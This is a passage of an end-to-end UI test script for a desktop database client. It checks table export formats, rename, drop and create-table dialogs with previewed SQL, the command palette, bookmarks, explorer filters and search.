  // Export streams the chosen tables without opening them: one file each into a folder,
  // never over a file that is there.
  {
    const folder = join(userDir, "tables");
    mkdirSync(folder, { recursive: true });
    writeFileSync(join(folder, "orders.csv"), "keep");
    await page.evaluate((target) => (window.__spelaionOpenFolder = target), folder);
    await ordersNode.click({ button: "right" });
    await page.getByRole("menuitem", { name: "Export 2 tables…" }).click();
    const dialog = page.getByRole("dialog", { name: "Export 2 tables" });
    // The last export was a TSV, with a semicolon for CSV and plain UTF-8 (SDB-66).
    await chooseExportFormat(dialog, "csv");
    await dialog.getByRole("combobox", { name: /^Delimiter/ }).selectOption(",");
    await dialog.getByRole("combobox", { name: /^Encoding/ }).selectOption("utf8Bom");
    await dialog.getByRole("button", { name: "Export…" }).click();
    await dialog.locator(".export-result", { hasText: "2 files" }).waitFor();
    await shot("05e-export-tables");
    await dialog.getByRole("button", { name: "Close", exact: true }).click();
    await page.evaluate(() => delete window.__spelaionOpenFolder);
    assert.equal(readFileSync(join(folder, "orders.csv"), "utf8"), "keep");
    const orders = readFileSync(join(folder, "orders (2).csv"), "utf8").trimEnd().split("\r\n");
    assert.equal(orders.length, 50_001);
    assert.ok(orders[0].startsWith("\ufeffid,"), orders[0]);
    assert.ok(readFileSync(join(folder, "customer.csv"), "utf8").startsWith("\ufeffid,"));
  }
  // The same tables as Parquet, named by a pattern the core renders (SDB-391).
  {
    const folder = join(userDir, "parquet");
    mkdirSync(folder, { recursive: true });
    const today = () => {
      const now = new Date();
      return `${now.getFullYear()}-${String(now.getMonth() + 1).padStart(2, "0")}-${String(now.getDate()).padStart(2, "0")}`;
    };
    const before = today();
    await page.evaluate((target) => (window.__spelaionOpenFolder = target), folder);
    await ordersNode.click({ button: "right" });
    await page.getByRole("menuitem", { name: "Export 2 tables\u2026" }).click();
    const dialog = page.getByRole("dialog", { name: "Export 2 tables" });
    await chooseExportFormat(dialog, "parquet");
    await dialog.locator(".export-file summary").click();
    await dialog.locator('input[name="export-name-pattern"]').fill("{schema}_{table}_{date}");
    await shot("05e2-export-parquet-light");
    await darkShot("05e2-export-parquet-dark");
    await dialog.getByRole("button", { name: "Export\u2026" }).click();
    await dialog.locator(".export-result", { hasText: "2 files" }).waitFor();
    await dialog.getByRole("button", { name: "Close", exact: true }).click();
    await page.evaluate(() => delete window.__spelaionOpenFolder);
    const written = readdirSync(folder).sort();
    const dates = [...new Set([before, today()])];
    assert.ok(
      dates.some((date) => JSON.stringify(written) === JSON.stringify([`main_customer_${date}.parquet`, `main_orders_${date}.parquet`])),
      written.join(", "),
    );
    for (const name of written) {
      const bytes = readFileSync(join(folder, name));
      assert.equal(bytes.subarray(0, 4).toString("latin1"), "PAR1", name);
      assert.equal(bytes.subarray(bytes.length - 4).toString("latin1"), "PAR1", name);
    }
  }
  // The same tables as one Excel workbook, a sheet each (SDB-390).
  {
    const folder = join(userDir, "xlsx");
    mkdirSync(folder, { recursive: true });
    const today = () => {
      const now = new Date();
      return `${now.getFullYear()}-${String(now.getMonth() + 1).padStart(2, "0")}-${String(now.getDate()).padStart(2, "0")}`;
    };
    const before = today();
    await page.evaluate((target) => (window.__spelaionOpenFolder = target), folder);
    await ordersNode.click({ button: "right" });
    await page.getByRole("menuitem", { name: "Export 2 tables\u2026" }).click();
    const dialog = page.getByRole("dialog", { name: "Export 2 tables" });
    await chooseExportFormat(dialog, "xlsx");
    await dialog.getByText("One workbook in the folder you choose", { exact: false }).waitFor();
    await dialog.locator(".export-file summary").click();
    await dialog.locator('input[name="export-name-pattern"]').fill("workbook_{date}");
    // A workbook is a zip already: no gzip.
    assert.equal(await dialog.getByRole("checkbox", { name: "Compress with gzip" }).isDisabled(), true);
    await shot("sdb-390-export-xlsx-light");
    await darkShot("sdb-390-export-xlsx-dark");
    await dialog.getByRole("button", { name: "Export\u2026" }).click();
    await dialog.locator(".export-result", { hasText: "a sheet each" }).waitFor();
    await dialog.getByRole("button", { name: "Close", exact: true }).click();
    await page.evaluate(() => delete window.__spelaionOpenFolder);
    const written = readdirSync(folder);
    const dates = [...new Set([before, today()])];
    assert.ok(dates.some((date) => JSON.stringify(written) === JSON.stringify([`workbook_${date}.xlsx`])), written.join(", "));
    const bytes = readFileSync(join(folder, written[0]));
    assert.equal(bytes.subarray(0, 4).toString("latin1"), "PK\x03\x04");
  }
  // A plain click forgets the choice without expanding the table.
  await ordersNode.click();
  assert.equal(await customerRow.getAttribute("aria-selected"), "false");
  assert.equal(await ordersNode.getAttribute("aria-expanded"), "false");
  // One table from the explorer: to a file, with a progress line and every row.
  {
    const path = join(userDir, "orders.json");
    await page.evaluate((target) => (window.__spelaionSavePath = target), path);
    await customerRow.click({ button: "right" });
    await page.getByRole("menuitem", { name: "Export…", exact: true }).click();
    const dialog = page.getByRole("dialog", { name: "Export customer" });
    await chooseExportFormat(dialog, "json");
    await dialog.getByRole("button", { name: "Export…" }).click();
    await dialog.locator(".export-result", { hasText: "Exported" }).waitFor();
    await dialog.getByRole("button", { name: "Close", exact: true }).click();
    await page.evaluate(() => delete window.__spelaionSavePath);
    const customers = JSON.parse(readFileSync(path, "utf8"));
    assert.ok(customers.length > 0);
    assert.ok("id" in customers[0]);
  }
  // Refresh: a table created from a query tab appears with F5 on its schema, and "Refresh all
  // schemas" sees it go; open folders stay open.
  const mainSchema = page.getByRole("button", { name: "Expand or collapse schema main" });
  const probeNode = page.getByRole("button", { name: "Expand or collapse refresh_probe", exact: true });
  await replaceQuery(panel, "create table refresh_probe (id integer);\ninsert into refresh_probe values (1);");
  await run(panel);
  await panel.getByText("Statement 2: 1 row", { exact: false }).waitFor();
  assert.equal(await tablesFolder.locator(".muted").innerText(), "3");
  await mainSchema.focus();
  await page.keyboard.press("F5");
  await probeNode.waitFor();
  assert.equal(await tablesFolder.locator(".muted").innerText(), "4");
  // Two rows: the next step waits for "1 row" in this same tab.
  await replaceQuery(panel, "drop table refresh_probe;\nselect 1 as dropped union all select 2;");
  await run(panel);
  await page.getByRole("button", { name: "Run anyway" }).click();
  await panel.locator(ROWS, { hasText: "2 rows" }).waitFor();
  await mainSchema.click({ button: "right" });
  await page.getByRole("menuitem", { name: "Refresh all schemas" }).click();
  await probeNode.waitFor({ state: "detached" });
  assert.equal(await tablesFolder.locator(".muted").innerText(), "3");
  assert.equal(await tablesFolder.getAttribute("aria-expanded"), "true");
  // Rename (ADR-026): the dialog shows the core's SQL, and it runs only from there.
  await replaceQuery(panel, "create table rename_probe (id integer, a integer);\nselect 1 as created union all select 2 union all select 3;");
  await run(panel);
  await panel.locator(ROWS, { hasText: "3 rows" }).waitFor();
  await mainSchema.focus();
  await page.keyboard.press("F5");
  const renameProbe = page.getByRole("button", { name: "Expand or collapse rename_probe", exact: true });
  await renameProbe.click({ button: "right" });
  await page.getByRole("menuitem", { name: "Rename…" }).click();
  const renameDialog = page.getByRole("dialog", { name: "Rename rename_probe" });
  await renameDialog.locator('input[name="newName"]').fill("renamed_probe");
  const changeSql = renameDialog.getByLabel("SQL that will run");
  await changeSql.filter({ hasText: "ALTER TABLE rename_probe RENAME TO renamed_probe;" }).waitFor();
  await shot("05h-rename-dialog");
  await renameDialog.getByRole("button", { name: "Rename", exact: true }).click();
  await renameDialog.waitFor({ state: "detached" });
  const renamedProbe = page.getByRole("button", { name: "Expand or collapse renamed_probe", exact: true });
  await renamedProbe.waitFor();
  assert.equal(await renameProbe.count(), 0);
  // Metadata tabs apply the existing reviewed object action and refresh both views.
  await renamedProbe.locator(".twisty").click();
  const renamedChildren = renamedProbe.locator("xpath=..");
  await renamedChildren.getByRole("button", { name: "Expand or collapse Columns", exact: true }).locator(".label").dblclick();
  const renamedOverview = page.getByRole("region", { name: "Columns of renamed_probe" });
  await renamedOverview.getByText("a", { exact: true }).waitFor();
  await renamedOverview.getByText("a", { exact: true }).locator("xpath=..").getByRole("button", { name: "Rename…" }).click();
  const renameFromOverview = page.getByRole("dialog", { name: "Rename column a of renamed_probe" });
  await renameFromOverview.locator('input[name="newName"]').fill("a_temp");
  await renameFromOverview.getByLabel("SQL that will run").filter({ hasText: "RENAME COLUMN a TO a_temp" }).waitFor();
  await renameFromOverview.getByRole("button", { name: "Rename", exact: true }).click();
  await renamedOverview.getByText("a_temp", { exact: true }).waitFor();
  await renamedOverview.getByRole("row").filter({ hasText: "a_temp" }).getByRole("button", { name: "Rename…" }).click();
  const restoreColumn = page.getByRole("dialog", { name: "Rename column a_temp of renamed_probe" });
  await restoreColumn.locator('input[name="newName"]').fill("a");
  await restoreColumn.getByLabel("SQL that will run").filter({ hasText: "RENAME COLUMN a_temp TO a" }).waitFor();
  await restoreColumn.getByRole("button", { name: "Rename", exact: true }).click();
  await renamedOverview.getByText("a", { exact: true }).waitFor();
  await page.keyboard.press("Control+w");
  await renamedProbe.locator(".twisty").click();
  // F2 on a column renames it; its table reads its columns again.
  await renamedProbe.locator(".twisty").click();
  const probeColumns = renamedProbe.locator("xpath=..");
  await probeColumns.locator(".leaf-row", { hasText: /^a/ }).focus();
  await page.keyboard.press("F2");
  const columnDialog = page.getByRole("dialog", { name: "Rename column a of renamed_probe" });
  await columnDialog.locator('input[name="newName"]').fill("amount");
  await columnDialog.getByLabel("SQL that will run").filter({ hasText: "ALTER TABLE renamed_probe RENAME COLUMN a TO amount;" }).waitFor();
  await page.keyboard.press("Enter");
  await columnDialog.waitFor({ state: "detached" });
  const amountColumn = probeColumns.locator(".leaf-row", { hasText: "amount" });
  await amountColumn.waitFor();
  // Ctrl+click chooses columns; a new index takes them in that order (opened, not run).
  const idColumn = probeColumns.locator(".leaf-row", { hasText: /^id/ });
  await amountColumn.click({ modifiers: ["Control"] });
  await idColumn.click({ modifiers: ["Control"] });
  assert.equal(await idColumn.getAttribute("aria-selected"), "true");
  await idColumn.click({ button: "right" });
  await page.getByRole("menuitem", { name: "New index on (amount, id)" }).click();
  await panel.locator(".cm-content", { hasText: "CREATE INDEX" }).waitFor();
  assert.equal(
    (await panel.locator(".cm-content").innerText()).trimEnd(),
    "CREATE INDEX renamed_probe_amount_id_idx ON renamed_probe (amount, id);",
  );
  // SQLite adds constraints only when it creates a table.
  await idColumn.click({ button: "right" });
  assert.equal(await page.getByRole("menuitem", { name: /^New unique constraint/ }).count(), 0);
  await page.keyboard.press("Escape");
  await idColumn.click();
  assert.equal(await idColumn.getAttribute("aria-selected"), "false");
  // Drop: the core's SQL first, without "Cascade" on SQLite, which has none.
  await amountColumn.click({ button: "right" });
  // The explorer's menus show each item's key beside it, as the tab menu does (SDB-85).
  const dropItem = page.getByRole("menuitem", { name: "Drop…" });
  assert.equal(await dropItem.locator(".menu-shortcut").innerText(), "Delete");
  assert.equal(await dropItem.getAttribute("aria-keyshortcuts"), "Delete");
  await dropItem.click();
  const dropColumn = page.getByRole("dialog", { name: "Drop renamed_probe.amount?" });
  await dropColumn.getByLabel("SQL that will run").filter({ hasText: "ALTER TABLE renamed_probe DROP COLUMN amount;" }).waitFor();
  assert.equal(await dropColumn.locator('input[name="cascade"]').count(), 0);
  await dropColumn.getByRole("button", { name: "Drop", exact: true }).click();
  await amountColumn.waitFor({ state: "detached" });
  await renamedProbe.locator(".twisty").click();
  await renamedProbe.focus();
  await page.keyboard.press("Delete");
  const dropTable = page.getByRole("dialog", { name: "Drop renamed_probe?" });
  await dropTable.getByLabel("SQL that will run").filter({ hasText: "DROP TABLE renamed_probe;" }).waitFor();
  await shot("05h-drop-dialog");
  await dropTable.getByRole("button", { name: "Drop", exact: true }).click();
  await renamedProbe.waitFor({ state: "detached" });
  // "New table…" on the Tables folder: the create table form (ADR-047). The core writes the
  // script, shown as it follows the form, and Create table runs exactly that.
  await tablesFolder.click({ button: "right" });
  await page.getByRole("menuitem", { name: "New table…" }).click();
  const newTable = page.getByRole("dialog", { name: "New table in main" });
  await newTable.getByLabel("Table name").fill("smoke_form_table");
  await newTable.getByRole("button", { name: "Add index" }).click();
  await newTable.getByLabel("Columns of index 1", { exact: true }).fill("name");
  await newTable.getByRole("button", { name: "Add foreign key" }).click();
  await newTable.getByLabel("Columns of foreign key 1", { exact: true }).fill("id");
  await newTable.getByLabel("Referenced table of foreign key 1", { exact: true }).fill("customer");
  await newTable.getByLabel("Referenced columns of foreign key 1", { exact: true }).fill("id");
  const newTableSql = newTable.getByLabel("SQL that will run");
  await newTableSql.filter({ hasText: "CREATE INDEX smoke_form_table_name_idx ON smoke_form_table (name);" }).waitFor();
  await newTableSql.filter({ hasText: "CONSTRAINT smoke_form_table_id_fkey FOREIGN KEY (id) REFERENCES customer (id)" }).waitFor();
  await shot("sdb-21-create-table");
  await darkShot("sdb-21-create-table-dark");
  await newTable.getByRole("button", { name: "Create table" }).click();
  await newTable.waitFor({ state: "detached" });
  const formTable = page.getByRole("button", { name: "Expand or collapse smoke_form_table", exact: true });
  await formTable.waitFor();
  assert.equal(await tablesFolder.locator(".muted").innerText(), "4");
  await formTable.focus();
  await page.keyboard.press("Delete");
  const dropFormTable = page.getByRole("dialog", { name: "Drop smoke_form_table?" });
  await dropFormTable.getByRole("button", { name: "Drop", exact: true }).click();
  await formTable.waitFor({ state: "detached" });
  assert.equal(await tablesFolder.locator(".muted").innerText(), "3");
  // Open object by name (Ctrl+Shift+D): found in the catalog, opened, and shown in the tree.
  const viewsFolder = page.getByRole("button", { name: "Expand or collapse Views", exact: true });
  await viewsFolder.click();
  assert.equal(await viewsFolder.getAttribute("aria-expanded"), "false");
  await page.keyboard.press("Control+Shift+D");
  const openObject = page.getByRole("dialog", { name: "Open object by name" });
  await openObject.getByRole("searchbox", { name: "Object name" }).fill("ORDERS");
  const results = openObject.getByRole("listbox", { name: "Objects found" });
  await results.getByRole("option").nth(1).waitFor();
  assert.deepEqual(
    await results.getByRole("option").locator(".label").allInnerTexts(),
    ["orders", "big_orders"],
  );
  await shot("05i-open-object");
  await page.keyboard.press("ArrowDown");
  await page.keyboard.press("Enter");
  await openObject.waitFor({ state: "detached" });
  await page.waitForFunction(() =>
    document.querySelector('[aria-label="Expand or collapse Views"]')?.getAttribute("aria-expanded") === "true",
  );
  await page.getByRole("button", { name: "Expand or collapse big_orders", exact: true }).waitFor();
  // The command palette (Ctrl+Shift+P): the registry's commands with their shortcuts, and the
  // objects the explorer has loaded with their actions. Nothing here changes the active tab.
  // Needs (e2e/steps.mjs): on Shop's tables and views, which the windows step left expanded.
  step("command palette: run a command, and an action on an object the explorer loaded", { needs: ["windows: a tab's results in their own window without running the query again, and a connection in its own window whose closing leaves the main window's sessions (SDB-30)"] });
  await page.keyboard.press("Control+Shift+P");
  const palette = page.getByRole("dialog", { name: "Command palette" });
  const paletteBox = palette.getByRole("combobox");
  const paletteResults = palette.getByRole("listbox", { name: "Commands and objects" });
  const paletteLabels = () => paletteResults.getByRole("option").locator(".palette-label").allInnerTexts();
  // Nothing typed: every command that can run, each with its shortcut.
  assert.equal(await paletteResults.locator('[data-command="tab.new"] .menu-shortcut').innerText(), "Ctrl+T");
  assert.equal(await paletteResults.locator('[data-command="tab.reopen"] .palette-label').innerText(), "Tab: Reopen closed tab");
  // A command: the history panel opens, and the palette is gone.
  await paletteBox.fill("query hist");
  assert.equal((await paletteLabels())[0], "View: Query history");
  await page.keyboard.press("Enter");
  await palette.waitFor({ state: "detached" });
  const historyPanel = page.getByRole("complementary", { name: "Query history", exact: true });
  await historyPanel.waitFor();
  await page.keyboard.press("Control+Shift+P");
  await paletteBox.fill("query hist");
  await page.keyboard.press("Enter");
  await historyPanel.waitFor({ state: "detached" });
  // Objects: from the explorer's catalog, best match first, with their kind, schema and connection.
  await page.keyboard.press("Control+Shift+P");
  await paletteBox.fill("ord");
  await paletteResults.locator(".palette-item", { hasText: "big_orders" }).waitFor();
  assert.deepEqual((await paletteLabels()).slice(0, 2), ["orders", "big_orders"]);
  assert.equal(await paletteResults.getByRole("option").first().locator(".palette-detail").innerText(), "Table · main · Shop (SQLite)");
  await shot("sdb-18-palette");
  await darkShot("sdb-18-palette-dark");
  // Enter lists the object's actions; Escape goes back to the search as it was.
  await page.keyboard.press("Enter");
  // The table's explorer menu, through the same functions (SDB-92), and the palette's own.
  const tableActions = await paletteLabels();
  assert.deepEqual(tableActions.slice(0, 10), ["Open data", "Open structure", "New console", "Open as SQL", "Export…", "Import data…", "Copy to another connection…", "ER diagram of related tables", "Copy name", "Copy qualified name"]);
  for (const label of ["Duplicate table…", "Rename…", "Drop…", "Generate DDL", "Generate SELECT"]) assert.ok(tableActions.includes(label), `${label} in ${tableActions.join(", ")}`);
  assert.equal(tableActions.at(-1), "Show in explorer");
  await shot("sdb-18-palette-actions");
  await page.keyboard.press("Escape");
  assert.equal(await paletteBox.inputValue(), "ord");
  await page.keyboard.press("Enter");
  await paletteBox.fill("copy name");
  assert.equal((await paletteLabels())[0], "Copy name");
  const copiedBeforePalette = await page.evaluate(() => window.__copied.length);
  await page.keyboard.press("Enter");
  await palette.waitFor({ state: "detached" });
  assert.equal(await copied(copiedBeforePalette + 1), "orders");
  {
    // Generate DDL from the palette opens the same SQL preview as the explorer's menu.
    await page.keyboard.press("Control+Shift+P");
    await paletteBox.fill("ord");
    await paletteResults.locator(".palette-item", { hasText: "big_orders" }).waitFor();
    await page.keyboard.press("Enter");
    await paletteBox.fill("generate ddl");
    assert.equal((await paletteLabels())[0], "Generate DDL");
    await page.keyboard.press("Enter");
    const ddl = page.getByRole("dialog", { name: "Generated SQL" });
    await page.waitForFunction(() => /CREATE TABLE/i.test(document.querySelector('[role="dialog"][aria-label="Generated SQL"] textarea')?.value ?? ""));
    await palette.waitFor({ state: "detached" });
    await ddl.getByRole("button", { name: "Close", exact: true }).click();
    await ddl.waitFor({ state: "detached" });
  }
  {
    // A schema the explorer read is a palette object too, with its menu's actions (SDB-441).
    await page.keyboard.press("Control+Shift+P");
    await paletteBox.fill("main");
    const schemaEntry = paletteResults.locator(".palette-item", { has: page.locator(".palette-detail", { hasText: /^Schema · Shop \(SQLite\)$/ }) });
    await schemaEntry.waitFor();
    await schemaEntry.click();
    const schemaActions = await paletteLabels();
    assert.equal(schemaActions[0], "New console");
    for (const label of ["Copy name", "Copy qualified name"]) assert.ok(schemaActions.includes(label), `${label} in ${schemaActions.join(", ")}`);
    assert.equal(schemaActions.at(-1), "Show in explorer");
    await paletteBox.fill("copy name");
    assert.equal((await paletteLabels())[0], "Copy name");
    const before = await page.evaluate(() => window.__copied.length);
    await page.keyboard.press("Enter");
    await palette.waitFor({ state: "detached" });
    assert.equal(await copied(before + 1), "main");
  }
  {
    // Copy diagnostic info (SDB-398): the version and the engines in use are there; no
    // connection's name, host, user or file, and no path of this computer.
    await page.keyboard.press("Control+Shift+P");
    await paletteBox.fill("diagnostic");
    assert.equal((await paletteLabels())[0], "General: Copy diagnostic info");
    const before = await page.evaluate(() => window.__copied.length);
    await page.keyboard.press("Enter");
    await palette.waitFor({ state: "detached" });
    const report = await copied(before + 1);
    const version = await page.evaluate(() => window.__TAURI_INTERNALS__.invoke("plugin:app|version"));
    assert.ok(report.includes(`Version: ${version}`), report);
    assert.match(report, /Engines in use: .*sqlite/, report);
    assert.match(report, /Plugins:\n {2}spelaiondb-plugin-/, report);
    for (const leak of ["127.0.0.1", "localhost", "bastion2", "Shop (SQLite)", "Postgres (Docker)", "MySQL (Docker)", "spelaion_test", "shop.db", userDir, userDir.replaceAll("\\", "/"), demo, demo.replaceAll("\\", "/")]) {
      assert.ok(!report.includes(leak), `${leak} is in the diagnostic info:\n${report}`);
    }
  }
  // Link with editor: the active tab (big_orders' data) is shown in the tree as it changes.
  await viewsFolder.click();
  assert.equal(await viewsFolder.getAttribute("aria-expanded"), "false");
  const linkWithEditor = page.getByRole("button", { name: "Link with editor" });
  // The toggle is a saved preference: it shows at once, and the core has it once saved.
  const linkSaved = (value) =>
    page.waitForFunction(
      async (expected) => (await window.__TAURI_INTERNALS__.invoke("get_explorer_preferences")).linkWithEditor === expected,
      value,
    );
  await linkWithEditor.click();
  await linkWithEditor.and(page.locator('[aria-pressed="true"]')).waitFor();
  await linkSaved(true);
  await page.waitForFunction(() =>
    document.querySelector('[aria-label="Expand or collapse Views"]')?.getAttribute("aria-expanded") === "true",
  );
  // Two quick clicks: the second lands while the first is saving and is saved after it, never
  // dropped (SDB-83), so the toggle ends where it started, shown and saved.
  // The core held `true` before them too, so its value cannot say when their two saves have
  // run: the core announces each saved explorer preference to the windows, so count those
  // announcements (SDB-624).
  await page.evaluate(async () => {
    const internals = window.__TAURI_INTERNALS__;
    window.__linkSaves = 0;
    const handler = internals.transformCallback((event) => {
      if (JSON.stringify(event.payload).includes("explorer")) window.__linkSaves += 1;
    });
    window.__linkSavesListener = await internals.invoke("plugin:event|listen", { event: "preferences-changed", target: { kind: "Any" }, handler });
  });
  await linkWithEditor.dblclick();
  await page.waitForFunction(() => window.__linkSaves >= 2);
  await linkSaved(true);
  assert.equal(await linkWithEditor.getAttribute("aria-pressed"), "true");
  await linkWithEditor.click();
  await linkWithEditor.and(page.locator('[aria-pressed="false"]')).waitFor();
  await linkSaved(false);
  // Bookmarks: listed above the connections; a click shows the object in the tree.
  await ordersNode.click({ button: "right" });
  await page.getByRole("menuitem", { name: "Add bookmark" }).click();
  const ordersBookmark = page.getByRole("button", { name: "Bookmark orders: open it", exact: true });
  await ordersBookmark.waitFor();
  assert.equal(await ordersBookmark.locator(".muted").innerText(), "Shop (SQLite) · main");
  await ordersNode.locator(".bookmark-star").waitFor();
  await tablesFolder.click();
  assert.equal(await tablesFolder.getAttribute("aria-expanded"), "false");
  await ordersBookmark.click();
  await page.waitForFunction(() =>
    document.querySelector('[aria-label="Expand or collapse Tables"]')?.getAttribute("aria-expanded") === "true",
  );
  await shot("05j-bookmarks");
  await ordersBookmark.click({ button: "right" });
  await page.getByRole("menuitem", { name: "Remove bookmark" }).click();
  await ordersBookmark.waitFor({ state: "detached" });
  assert.equal(await ordersNode.locator(".bookmark-star").count(), 0);
  // big_orders' data tab, opened by name above, is closed: later steps look for "orders" tabs.
  await page.keyboard.press("Control+w");
  await page.locator(".tabbar .tab", { hasText: "big_orders" }).waitFor({ state: "detached" });
  assert.equal(await tablesFolder.locator(".muted").innerText(), "3");
  // Quick filter (Ctrl+Shift+F): only what matches by name, plus the expanded connections.
  await page.keyboard.press("Control+Shift+F");
  const quickFilter = page.getByRole("searchbox", { name: "Filter the explorer" });
  await quickFilter.waitFor();
  await page.waitForFunction(() => document.activeElement?.getAttribute("aria-label") === "Filter the explorer");
  await page.keyboard.insertText("ord");
  await page.getByRole("button", { name: "Expand or collapse customer", exact: true }).waitFor({ state: "detached" });
  await ordersNode.waitFor();
  await page.getByRole("button", { name: "Expand or collapse big_orders", exact: true }).waitFor();
  assert.equal(await tablesFolder.locator(".muted").innerText(), "1");
  assert.equal(await page.locator('.connection-row:has-text("MariaDB (Docker)")').count(), 0);
  await page.keyboard.press("Escape");
  assert.equal(await quickFilter.inputValue(), "");
  await page.locator('.connection-row:has-text("MariaDB (Docker)")').waitFor();
  await page.keyboard.press("Escape");
  await page.locator(".explorer-filter.open").waitFor({ state: "detached" });
  assert.equal(await tablesFolder.locator(".muted").innerText(), "3");
  // Filters as in DBeaver: right-click a folder, Configure filter…; the folder says it is filtered.
  const customerNode = page.getByRole("button", { name: "Expand or collapse customer", exact: true });
  const filterDialog = page.getByRole("dialog", { name: "Filter of tables, views and other objects for Shop (SQLite)" });
  await tablesFolder.click({ button: "right" });
  await page.getByRole("menuitem", { name: "Configure filter…" }).click();
  await filterDialog.locator('input[name="objects.exclude"]').fill("CUST*");
  await filterDialog.getByRole("button", { name: "Apply" }).click();
  await filterDialog.waitFor({ state: "detached" });
  await customerNode.waitFor({ state: "detached" });
  assert.equal(await tablesFolder.locator(".muted").innerText(), "2");
  await tablesFolder.locator(".tag", { hasText: "filtered" }).waitFor();
  await shot("05h-filtered-folder");
  // Filtered on this computer instead of in the catalog query: the same tables.
  const setServerSide = (checked) =>
    withSettings("explorer", async (settings) => {
      await settings.locator('input[name="serverSideFilters"]').setChecked(checked);
      await page.waitForFunction((want) => {
        const input = document.querySelector('input[name="serverSideFilters"]');
        return input?.checked === want && !input.disabled;
      }, checked);
    });
  await setServerSide(false);
  await mainSchema.focus();
  await page.keyboard.press("F5");
  await ordersNode.waitFor();
  assert.equal(await customerNode.count(), 0);
  assert.equal(await tablesFolder.locator(".muted").innerText(), "2");
  await setServerSide(true);
  await tablesFolder.click({ button: "right" });
  await page.getByRole("menuitem", { name: "Configure filter…" }).click();
  assert.equal(await filterDialog.locator('input[name="objects.exclude"]').inputValue(), "CUST*");
  await filterDialog.getByRole("button", { name: "Show everything" }).click();
  await customerNode.waitFor();
  assert.equal(await tablesFolder.locator(".tag").count(), 0);
  // "Hide" and "Show only" on one object write its name into the same filter.
  await customerNode.click({ button: "right" });
  await page.getByRole("menuitem", { name: "Hide customer" }).click();
  await customerNode.waitFor({ state: "detached" });
  await ordersNode.click({ button: "right" });
  await page.getByRole("menuitem", { name: "Show only orders" }).click();
  await page.getByRole("button", { name: "Expand or collapse product", exact: true }).waitFor({ state: "detached" });
  assert.equal(await tablesFolder.locator(".muted").innerText(), "1");
  await tablesFolder.click({ button: "right" });
  await page.getByRole("menuitem", { name: "Configure filter…" }).click();
  assert.equal(await filterDialog.locator('input[name="objects.include"]').inputValue(), "orders");
  assert.equal(await filterDialog.locator('input[name="objects.exclude"]').inputValue(), "customer");
  await filterDialog.getByRole("button", { name: "Show everything" }).click();
  await customerNode.waitFor();
  assert.equal(await tablesFolder.locator(".muted").innerText(), "3");
  // Only the connected connections: Shop is open; nothing has connected to the Docker ones yet.
  const connectedOnly = page.getByRole("button", { name: "Show only connected connections" });
  await connectedOnly.click();
  await page.locator('.connection-row:has-text("MariaDB (Docker)")').waitFor({ state: "detached" });
  assert.equal(await page.locator('.connection-row:has-text("Postgres (Docker)")').count(), 0);
  assert.equal(await page.locator('.connection-row:has-text("Shop (SQLite)")').count(), 1);
  assert.equal(await connectedOnly.getAttribute("aria-pressed"), "true");
  await connectedOnly.click();
  await page.locator('.connection-row:has-text("MariaDB (Docker)")').waitFor();
  await ordersNode.click({ button: "right" });
  await page.getByRole("menuitem", { name: "Count rows" }).click();
  const exactCount = ordersNode.locator('[title="Exact row count: 50,000"]');
  await exactCount.waitFor();
  assert.equal(await exactCount.innerText(), "50K");
  assert.equal(await ordersNode.getAttribute("aria-description"), "Exact row count: 50,000");
  await setLanguage("es");
  const ordersNodeEs = page.getByRole("button", { name: "Expandir o contraer orders", exact: true });
  const spanishCount = ordersNodeEs.locator('[title="Número exacto de filas: 50.000"]');
  await spanishCount.waitFor();
  assert.equal(await spanishCount.innerText(), new Intl.NumberFormat("es", { notation: "compact", maximumFractionDigits: 1 }).format(50_000));
  await setLanguage("en");

  // Needs (e2e/steps.mjs): in the catalog of Shop, which the explorer step loaded.
  step("search: names from the explorer's catalog, and a value found in the chosen tables", { needs: ["history: successes, error", "explorer: view rows and generate SQL written by the core"] });
  {
    // Ctrl+H shows the search panel with its box focused.
    await page.keyboard.press("Control+h");
    const search = page.getByRole("complementary", { name: "Search", exact: true });
    await search.waitFor();
    await page.waitForFunction(() => document.activeElement?.getAttribute("aria-label") === "Table, view, routine or column name…");
    // Names: what the explorer read, and each schema's columns read once from the catalog.
    await page.keyboard.insertText("customer");
    const columnHit = search.locator(".search-hit").filter({ has: page.locator(".search-hit-name", { hasText: /^orders\.customer_id$/ }) });
    await columnHit.waitFor();
    const firstHit = search.locator(".search-hit").first();
    assert.equal(await firstHit.locator(".search-hit-name").innerText(), "customer");
    assert.equal(await firstHit.locator(".search-hit-meta").innerText(), "main · Table");
    await search.locator(".search-status", { hasText: /^\d+ matches$/ }).waitFor();
    await shot("sdb-26-names");
    // Columns can be left out.
    await search.getByLabel("Include columns").uncheck();
    await columnHit.waitFor({ state: "detached" });
    await search.getByLabel("Include columns").check();
    await columnHit.waitFor();
    // A column opens its table's data.
    const tabsBefore = await page.locator(".tabbar .tab").count();
    await columnHit.click();
    await activeTabNamed("orders").waitFor();
    // Closed once its first page is in: a tab still connecting is not the one to test here.
    await panel.locator(".table-range").filter({ hasText: "rows 1–500" }).waitFor();
    await page.keyboard.press("Control+w");
    await page.waitForFunction((n) => document.querySelectorAll(".tabbar .tab").length === n, tabsBefore);
    // Data: one SELECT per chosen table, the value bound by the core, reads only.
    await search.getByRole("radio", { name: "Data" }).click();
    const valueBox = search.getByRole("searchbox", { name: "Value to find in the tables…" });
    await valueBox.fill("CUSTOMER42@");
    const searchData = search.getByRole("button", { name: "Search data" });
    assert.equal(await searchData.isDisabled(), true);
    await search.getByText("Choose at least one table.", { exact: true }).waitFor();
    await search.getByRole("button", { name: "Select shown" }).click();
    await search.getByText("4 of 4 tables chosen", { exact: true }).waitFor();
    await searchData.click();
    await search.locator(".search-status", { hasText: "1 hit in 4 tables." }).waitFor();
    const dataHit = search.locator(".search-hit", { hasText: "id = 42" });
    assert.equal(await dataHit.locator(".search-hit-column").innerText(), "email");
    assert.equal(await dataHit.locator(".search-hit-match code").innerText(), "customer42@example.com");
    await shot("sdb-26-data");
    await darkShot("sdb-26-data-dark");
    // Match case finds nothing with the value in capitals.
    await search.getByText("Options", { exact: true }).click();
    await search.getByLabel("Match case").check();
    await searchData.click();
    await search.locator(".search-status", { hasText: "0 hits in 4 tables." }).waitFor();
    await search.getByLabel("Match case").uncheck();
    await searchData.click();
    await dataHit.waitFor();
    // A hit opens the table data tab filtered to its row by the core's filter.
    await dataHit.click();
    await activeTabNamed("customer").waitFor();
    await panel.locator(".table-range").filter({ hasText: "rows 1–1" }).waitFor();
    assert.equal(await panel.getByRole("textbox", { name: "WHERE" }).inputValue(), "id = 42");
    await page.keyboard.press("Control+w");
